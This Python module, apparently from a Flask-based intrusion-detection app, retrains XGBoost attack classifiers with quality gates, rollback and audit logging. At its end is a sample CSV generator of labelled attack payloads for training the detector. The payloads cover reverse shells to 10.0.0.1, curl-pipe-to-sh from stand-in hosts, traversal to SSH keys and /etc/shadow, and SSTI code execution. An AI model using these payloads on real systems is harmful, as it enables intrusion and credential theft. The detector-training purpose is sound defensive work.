            _set_retrain_state(stage=f'Scaling 14 fitur & melatih XGBoost ({len(full_df):,} baris)...', progress_pct=55)

            X = full_df[CICIDS_14_FEATURES].values.astype(np.float32)
            le = LabelEncoder()
            y = le.fit_transform(full_df['label'])
            classes_list = [str(c) for c in le.classes_]

            X_train, X_test, y_train, y_test = train_test_split(X, y, test_size=0.2, random_state=42, stratify=y)
            scaler = StandardScaler()
            X_train_sc = scaler.fit_transform(X_train)
            X_test_sc = scaler.transform(X_test)
            sw = compute_sample_weight(class_weight='balanced', y=y_train)

            xgb = XGBClassifier(
                n_estimators=150,
                max_depth=6,
                learning_rate=0.15,
                subsample=0.85,
                colsample_bytree=0.85,
                eval_metric='mlogloss',
                n_jobs=-1,
                random_state=42,
            )
            xgb.fit(X_train_sc, y_train, sample_weight=sw)

            _set_retrain_state(stage='Evaluasi akurasi & Hot-Reload model Flow...', progress_pct=85)
            y_pred = xgb.predict(X_test_sc)
            acc_after = float(accuracy_score(y_test, y_pred))
            f1_weighted = float(f1_score(y_test, y_pred, average='weighted', zero_division=0))
            f1_macro = float(f1_score(y_test, y_pred, average='macro', zero_division=0))

            if (not force_save) and (acc_before is not None) and (acc_after < float(acc_before) - 0.05):
                raise ValueError(
                    f"Quality Gate menolak model flow baru karena akurasi turun drastis: "
                    f"{acc_before * 100:.2f}% -> {acc_after * 100:.2f}%. Model lama tetap dipertahankan."
                )

            target_path = Config.CICIDS_MODEL_PATH
            bundle = {
                'xgb_model': xgb,
                'scaler': scaler,
                'label_encoder': le,
                'classes': classes_list,
                'features': list(CICIDS_14_FEATURES),
                'algorithm': 'XGBoost',
                'metrics': {
                    'accuracy': acc_after,
                    'f1_weighted': f1_weighted,
                    'f1_macro': f1_macro,
                },
            }
            _atomic_swap_model(bundle, target_path)
            ok_reload, reload_msg = flow_detector.reload(target_path)
            if not ok_reload:
                raise RuntimeError(reload_msg)

            for ds in used_ds_objs:
                ds.status = 'trained'

            dur = round(time.time() - start_ts, 2)
            log_row.status = 'success'
            log_row.datasets_used = json.dumps(datasets_meta)
            log_row.total_rows = int(len(full_df))
            log_row.classes_trained = json.dumps(classes_list)
            log_row.acc_before = float(acc_before) if acc_before is not None else None
            log_row.acc_after = acc_after
            log_row.f1_before = float(f1_before) if f1_before is not None else None
            log_row.f1_after = f1_weighted
            log_row.duration_sec = dur
            log_row.message = (
                f"Berhasil melatih ulang model Network Flow ({len(classes_list)} kelas: {', '.join(classes_list)}) "
                f"dalam {dur}s. Akurasi uji: {acc_after * 100:.2f}%, F1-weighted: {f1_weighted * 100:.2f}%."
            )
            log_row.finished_at = datetime.utcnow()

            audit = AdminAuditLog(
                actor_user_id=triggered_by_id,
                actor_email='superadmin',
                action='RETRAIN_CICIDS_FLOW_MODEL',
                target_type='MLModel',
                target_id='cicids_flow',
                details=log_row.message[:500],
                ip_address='127.0.0.1',
            )
            db.session.add(audit)
            db.session.commit()
            _set_retrain_state(is_running=False, stage='Selesai', progress_pct=100, error=None)

    except Exception as exc:
        dur = round(time.time() - start_ts, 2)
        try:
            with flask_app.app_context():
                from models import RetrainLog, db
                log_row = db.session.get(RetrainLog, log_id)
                if log_row:
                    log_row.status = 'failed'
                    log_row.duration_sec = dur
                    log_row.message = str(exc)
                    log_row.finished_at = datetime.utcnow()
                    db.session.commit()
        except Exception:
            pass
        _set_retrain_state(is_running=False, stage='Gagal', progress_pct=0, error=str(exc))


def _train_custom_tabular_worker(flask_app, log_id, triggered_by_id, force_save=False):
    start_ts = time.time()
    try:
        with flask_app.app_context():
            from models import AdminAuditLog, RetrainLog, TrainingDataset, db

            log_row = db.session.get(RetrainLog, log_id)
            old_info = custom_tabular_detector.get_model_info()
            acc_before = old_info.get('metrics', {}).get('accuracy')
            f1_before = old_info.get('metrics', {}).get('f1_weighted')

            _set_retrain_state(stage='Memuat dataset Tabel Kustom aktif...', progress_pct=15)
            active_ds = (
                TrainingDataset.query
                .filter_by(model_type='custom_tabular', is_active=True)
                .order_by(TrainingDataset.id.asc())
                .all()
            )
            if not active_ds:
                raise ValueError("Belum ada dataset Tabel Kustom yang aktif untuk dilatih. Unggah CSV tabel berlabel terlebih dahulu.")

            # Kelompokkan dataset berdasarkan skema kolom fitur numeriknya
            schema_groups = {}
            datasets_meta = []
            used_ds_objs = []

            for ds in active_ds:
                if not os.path.exists(ds.file_path):
                    continue
                df_ds = _read_csv_flexible(ds.file_path)
                lbl_c = ds.label_col
                if lbl_c not in df_ds.columns:
                    continue
                feat_cols = _extract_tabular_feature_cols(df_ds, lbl_c)
                if len(feat_cols) < 3:
                    continue

                sig = tuple(f.lower().strip() for f in feat_cols)
                sub = df_ds[feat_cols + [lbl_c]].copy()
                for fc in feat_cols:
                    sub[fc] = pd.to_numeric(sub[fc], errors='coerce')
                sub.replace([np.inf, -np.inf], np.nan, inplace=True)
                sub['__label__'] = sub[lbl_c].apply(lambda x: _normalize_web_label(x, fallback_attack_name=ds.name))
                sub = sub.dropna(subset=feat_cols)
                sub = sub[sub['__label__'] != '']
                if len(sub) < 10:
                    continue

                if sig not in schema_groups:
                    schema_groups[sig] = {
                        'names': [],
                        'features': feat_cols,
                        'frames': [],
                    }
                else:
                    # Samakan nama kolom ke grup pertama
                    rename_map = dict(zip(feat_cols, schema_groups[sig]['features']))
                    sub.rename(columns=rename_map, inplace=True)

                schema_groups[sig]['names'].append(ds.name)
                schema_groups[sig]['frames'].append(sub[schema_groups[sig]['features'] + ['__label__']])
                datasets_meta.append(f"DS#{ds.id}:{ds.name} ({len(sub)})")
                used_ds_objs.append(ds)

            if not schema_groups:
                raise ValueError("Tidak ada data tabel numerik valid yang dapat dilatih.")

            trained_schemas = []
            all_classes = []
            total_rows_trained = 0
            accs = []
            f1s = []

            total_groups = len(schema_groups)
            for idx_g, (_, grp) in enumerate(schema_groups.items(), start=1):
                schema_name = ' + '.join(dict.fromkeys(grp['names']))[:120]
                feat_cols = grp['features']
                _set_retrain_state(
                    stage=f"Melatih skema tabel {idx_g}/{total_groups}: {schema_name} ({len(feat_cols)} fitur)...",
                    progress_pct=30 + int(45 * (idx_g - 1) / max(total_groups, 1)),
                )

                full_df = pd.concat(grp['frames'], ignore_index=True)
                # Batasi maks 15.000 sampel per kelas agar pelatihan sangat cepat (<5 detik per skema)
                balanced_parts = [
                    g.sample(n=min(len(g), 15000), random_state=42)
                    for _, g in full_df.groupby('__label__', group_keys=False)
                    if len(g) >= 5
                ]
                if not balanced_parts:
                    continue
                full_df = pd.concat(balanced_parts, ignore_index=True)
                vc = full_df['__label__'].value_counts()
                if len(vc) < 2:
                    raise ValueError(
                        f"Skema '{schema_name}' hanya memiliki 1 kelas ({list(vc.index)}). "
                        "Minimal dibutuhkan 2 kelas (mis. Serangan & Normal)."
                    )

                total_rows_trained += int(len(full_df))
                le = LabelEncoder()
                y = le.fit_transform(full_df['__label__'].values)
                X = full_df[feat_cols].values.astype(np.float32)

                X_train, X_test, y_train, y_test = train_test_split(
                    X, y, test_size=0.2, random_state=42, stratify=y
                )
                scaler = StandardScaler()
                X_train_sc = scaler.fit_transform(X_train)
                X_test_sc = scaler.transform(X_test)

                sample_weights = compute_sample_weight(class_weight='balanced', y=y_train)
                num_classes = len(le.classes_)
                eval_metric = 'logloss' if num_classes == 2 else 'mlogloss'

                xgb_clf = XGBClassifier(
                    n_estimators=120,
                    max_depth=6,
                    learning_rate=0.15,
                    subsample=0.85,
                    colsample_bytree=0.85,
                    tree_method='hist',
                    eval_metric=eval_metric,
                    n_jobs=-1,
                    random_state=42,
                )
                xgb_clf.fit(X_train_sc, y_train, sample_weight=sample_weights)

                y_pred = xgb_clf.predict(X_test_sc)
                acc_sc = float(accuracy_score(y_test, y_pred))
                f1_sc = float(f1_score(y_test, y_pred, average='weighted'))
                accs.append(acc_sc)
                f1s.append(f1_sc)

                cls_list = [str(c) for c in le.classes_]
                for c in cls_list:
                    if c not in all_classes:
                        all_classes.append(c)

                trained_schemas.append({
                    'name': schema_name,
                    'features': feat_cols,
                    'scaler': scaler,
                    'model': xgb_clf,
                    'label_encoder': le,
                    'classes': cls_list,
                    'metrics': {'accuracy': acc_sc, 'f1_weighted': f1_sc},
                    'trained_at': datetime.utcnow().isoformat() + 'Z',
                })

            if not trained_schemas:
                raise ValueError("Gagal membentuk skema model tabel kustom yang valid.")

            acc_after = float(sum(accs) / len(accs))
            f1_weighted = float(sum(f1s) / len(f1s))

            if not force_save and acc_after < 0.55:
                raise ValueError(
                    f"Quality Gate menolak model tabel: akurasi rata-rata uji terlalu rendah ({acc_after * 100:.1f}% < 55%). "
                    "Periksa kualitas label pada CSV Anda."
                )

            _set_retrain_state(stage='Menyimpan bundel model tabel secara atomik & hot-reload...', progress_pct=90)
            target_path = Config.CUSTOM_TABULAR_MODEL_PATH
            bundle = {
                'schemas': trained_schemas,
                'updated_at': datetime.utcnow().isoformat() + 'Z',
            }
            _atomic_swap_model(bundle, target_path)
            ok_reload, reload_msg = custom_tabular_detector.reload(target_path)
            if not ok_reload:
                raise RuntimeError(reload_msg)

            for ds in used_ds_objs:
                ds.status = 'trained'

            dur = round(time.time() - start_ts, 2)
            log_row.status = 'success'
            log_row.datasets_used = json.dumps(datasets_meta)
            log_row.total_rows = total_rows_trained
            log_row.classes_trained = json.dumps(all_classes)
            log_row.acc_before = float(acc_before) if acc_before is not None else None
            log_row.acc_after = acc_after
            log_row.f1_before = float(f1_before) if f1_before is not None else None
            log_row.f1_after = f1_weighted
            log_row.duration_sec = dur
            log_row.message = (
                f"Berhasil melatih {len(trained_schemas)} skema Model Tabel Kustom "
                f"({len(all_classes)} kelas: {', '.join(all_classes)}) dalam {dur}s. "
                f"Akurasi uji: {acc_after * 100:.2f}%, F1-weighted: {f1_weighted * 100:.2f}%."
            )
            log_row.finished_at = datetime.utcnow()

            audit = AdminAuditLog(
                actor_user_id=triggered_by_id,
                actor_email='superadmin',
                action='RETRAIN_CUSTOM_TABULAR_MODEL',
                target_type='MLModel',
                target_id='custom_tabular',
                details=log_row.message[:500],
                ip_address='127.0.0.1',
            )
            db.session.add(audit)
            db.session.commit()
            _set_retrain_state(is_running=False, stage='Selesai', progress_pct=100, error=None)

    except Exception as exc:
        dur = round(time.time() - start_ts, 2)
        try:
            with flask_app.app_context():
                from models import RetrainLog, db
                log_row = db.session.get(RetrainLog, log_id)
                if log_row:
                    log_row.status = 'failed'
                    log_row.duration_sec = dur
                    log_row.message = str(exc)
                    log_row.finished_at = datetime.utcnow()
                    db.session.commit()
        except Exception:
            pass
        _set_retrain_state(is_running=False, stage='Gagal', progress_pct=0, error=str(exc))


def start_retrain_async(flask_app, model_type, triggered_by_id, include_base=True, force_save=False):
    """Memulai proses pelatihan ulang AI pada thread background dengan proteksi anti-concurrent."""
    if model_type not in ('web_attack', 'cicids_flow', 'custom_tabular'):
        return False, "Tipe model tidak dikenal.", None

    with _retrain_lock:
        if _retrain_state['is_running']:
            return False, f"Pelatihan model {_retrain_state['model_type']} masih berjalan. Tunggu hingga selesai.", None
        _retrain_state.update({
            'is_running': True,
            'model_type': model_type,
            'log_id': None,
            'stage': 'Menginisialisasi pelatihan...',
            'progress_pct': 5,
            'error': None,
        })

    from models import RetrainLog, db
    log_row = RetrainLog(
        triggered_by=triggered_by_id,
        model_type=model_type,
        status='running',
        message='Pelatihan sedang berjalan di latar belakang...',
    )
    db.session.add(log_row)
    db.session.commit()
    log_id = log_row.id
    _set_retrain_state(log_id=log_id)

    if model_type == 'web_attack':
        t = threading.Thread(
            target=_train_web_attack_worker,
            args=(flask_app, log_id, triggered_by_id, include_base, force_save),
            daemon=True,
            name='RetrainWebAttack',
        )
    elif model_type == 'custom_tabular':
        t = threading.Thread(
            target=_train_custom_tabular_worker,
            args=(flask_app, log_id, triggered_by_id, force_save),
            daemon=True,
            name='RetrainCustomTabular',
        )
    else:
        t = threading.Thread(
            target=_train_cicids_flow_worker,
            args=(flask_app, log_id, triggered_by_id, force_save),
            daemon=True,
            name='RetrainCicidsFlow',
        )
    t.start()
    return True, "Proses pelatihan ulang model dimulai di latar belakang.", log_id


def rollback_model(model_type, triggered_by_id):
    """Mengembalikan model ke versi cadangan (.bak) sebelum retrain terakhir."""
    with _retrain_lock:
        if _retrain_state['is_running']:
            return False, "Tidak dapat rollback saat proses pelatihan sedang berjalan."

    if model_type == 'web_attack':
        target_path = Config.WEB_ATTACK_MODEL_PATH
        detector = web_attack_detector
    elif model_type == 'cicids_flow':
        target_path = Config.CICIDS_MODEL_PATH
        detector = flow_detector
    elif model_type == 'custom_tabular':
        target_path = Config.CUSTOM_TABULAR_MODEL_PATH
        detector = custom_tabular_detector
    else:
        return False, "Tipe model tidak valid."

    bak_path = target_path + '.bak'
    if not os.path.exists(bak_path):
        return False, "File cadangan (.bak) tidak ditemukan. Belum pernah dilakukan retrain sebelumnya."

    shutil.copy2(bak_path, target_path)
    ok, msg = detector.reload(target_path)
    if not ok:
        return False, msg

    from models import RetrainLog, db
    info = detector.get_model_info()
    log_row = RetrainLog(
        triggered_by=triggered_by_id,
        model_type=model_type,
        status='rolled_back',
        classes_trained=json.dumps(info.get('classes', [])),
        acc_after=info.get('metrics', {}).get('accuracy'),
        f1_after=info.get('metrics', {}).get('f1_weighted'),
        message=f"Model {model_type} berhasil dikembalikan (rollback) ke versi sebelumnya.",
        finished_at=datetime.utcnow(),
    )
    db.session.add(log_row)
    db.session.commit()
    return True, f"Model {model_type} berhasil di-rollback dan dimuat ulang ke memori."


def generate_sample_web_csv():
    """Menghasilkan CSV contoh berisi kelas serangan baru (Command Injection, Path Traversal, SSTI) untuk uji/demo."""
    rows = [
        # Command Injection (20)
        ("; cat /etc/passwd", "Command Injection"),
        ("| whoami", "Command Injection"),
        ("&& id && uname -a", "Command Injection"),
        ("127.0.0.1; ls -la /var/www", "Command Injection"),
        ("$(cat /etc/shadow)", "Command Injection"),
        ("`whoami`", "Command Injection"),
        ("ping -c 4 127.0.0.1; rm -rf /tmp/test", "Command Injection"),
        ("; nc -e /bin/sh 10.0.0.1 4444", "Command Injection"),
        ("| curl http://evil.example/shell.sh | sh", "Command Injection"),
        ("&& wget http://attacker.local/bot.py", "Command Injection"),
        ("test; python3 -c 'import os; os.system(\"id\")'", "Command Injection"),
        ("; powershell -enc JABjAGwAaQBlAG4AdAA=", "Command Injection"),
        ("|| netstat -an", "Command Injection"),
        ("1; /bin/bash -i >& /dev/tcp/10.0.0.1/9001 0>&1", "Command Injection"),
        ("host=google.com; cat /proc/version", "Command Injection"),
        ("ip=8.8.8.8 && env", "Command Injection"),
        ("cmd=dir & whoami /all", "Command Injection"),
        ("file=a.txt; chmod 777 /etc/hosts", "Command Injection"),
        ("$(curl -s http://192.168.1.5/p.sh)", "Command Injection"),
        ("foo | awk 'BEGIN {system(\"/bin/sh\")}'", "Command Injection"),
        # Path Traversal (20)
        ("../../../../etc/passwd", "Path Traversal"),
        ("../../../windows/win.ini", "Path Traversal"),
        ("..%2f..%2f..%2fetc%2fpasswd", "Path Traversal"),
        ("/download?file=../../../../etc/shadow", "Path Traversal"),
        ("..\\..\\..\\boot.ini", "Path Traversal"),
        ("....//....//....//etc/passwd", "Path Traversal"),
        ("/view?page=../../../var/log/apache2/access.log", "Path Traversal"),
        ("%2e%2e/%2e%2e/%2e%2e/etc/hosts", "Path Traversal"),
        ("/static/../../../../proc/self/environ", "Path Traversal"),
        ("?template=../../../../config/database.yml", "Path Traversal"),
        ("?doc=../../../.env", "Path Traversal"),
        ("/image?path=../../../../../etc/group", "Path Traversal"),
        ("..%252f..%252f..%252fetc%252fpasswd", "Path Traversal"),
        ("/export?f=../../../../root/.ssh/id_rsa", "Path Traversal"),
        ("?include=../../../app/config.php", "Path Traversal"),
        ("/read?src=../../../../var/www/html/.htaccess", "Path Traversal"),
        ("..\\..\\..\\Windows\\System32\\drivers\\etc\\hosts", "Path Traversal"),
        ("/assets/..%5c..%5c..%5csecret.txt", "Path Traversal"),
        ("?file=/../../../../etc/issue", "Path Traversal"),
        ("/load?name=../../../backup/db.sql", "Path Traversal"),
        # SSTI (20)
        ("{{7*7}}", "SSTI"),
        ("{{config.items()}}", "SSTI"),
        ("${7*7}", "SSTI"),
        ("{{''.__class__.__mro__[1].__subclasses__()}}", "SSTI"),
        ("{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}", "SSTI"),
        ("<%= 7 * 7 %>", "SSTI"),
        ("#{7*7}", "SSTI"),
        ("{{cycler.__init__.__globals__.os.popen('whoami').read()}}", "SSTI"),
        ("{{lipsum.__globals__['os'].popen('ls').read()}}", "SSTI"),
        ("${T(java.lang.Runtime).getRuntime().exec('id')}", "SSTI"),
        ("{{self._TemplateReference__context.namespace.__init__.__globals__}}", "SSTI"),
        ("{{url_for.__globals__['__builtins__']}}", "SSTI"),
        ("*{T(org.apache.commons.io.IOUtils).toString()}", "SSTI"),
        ("{{get_flashed_messages.__globals__}}", "SSTI"),
        ("{{7*'7'}}", "SSTI"),
        ("${{7*7}}", "SSTI"),
        ("{{request.environ}}", "SSTI"),
        ("{{namespace.__init__.__globals__.os.popen('uname -a').read()}}", "SSTI"),
        ("@(1+2)", "SSTI"),
        ("{{config['SECRET_KEY']}}", "SSTI"),
    ]
    si = io.StringIO()
    w = csv.writer(si)
    w.writerow(['payload', 'attack_type'])
    for p, l in rows:
        w.writerow([p, l])
    return si.getvalue()

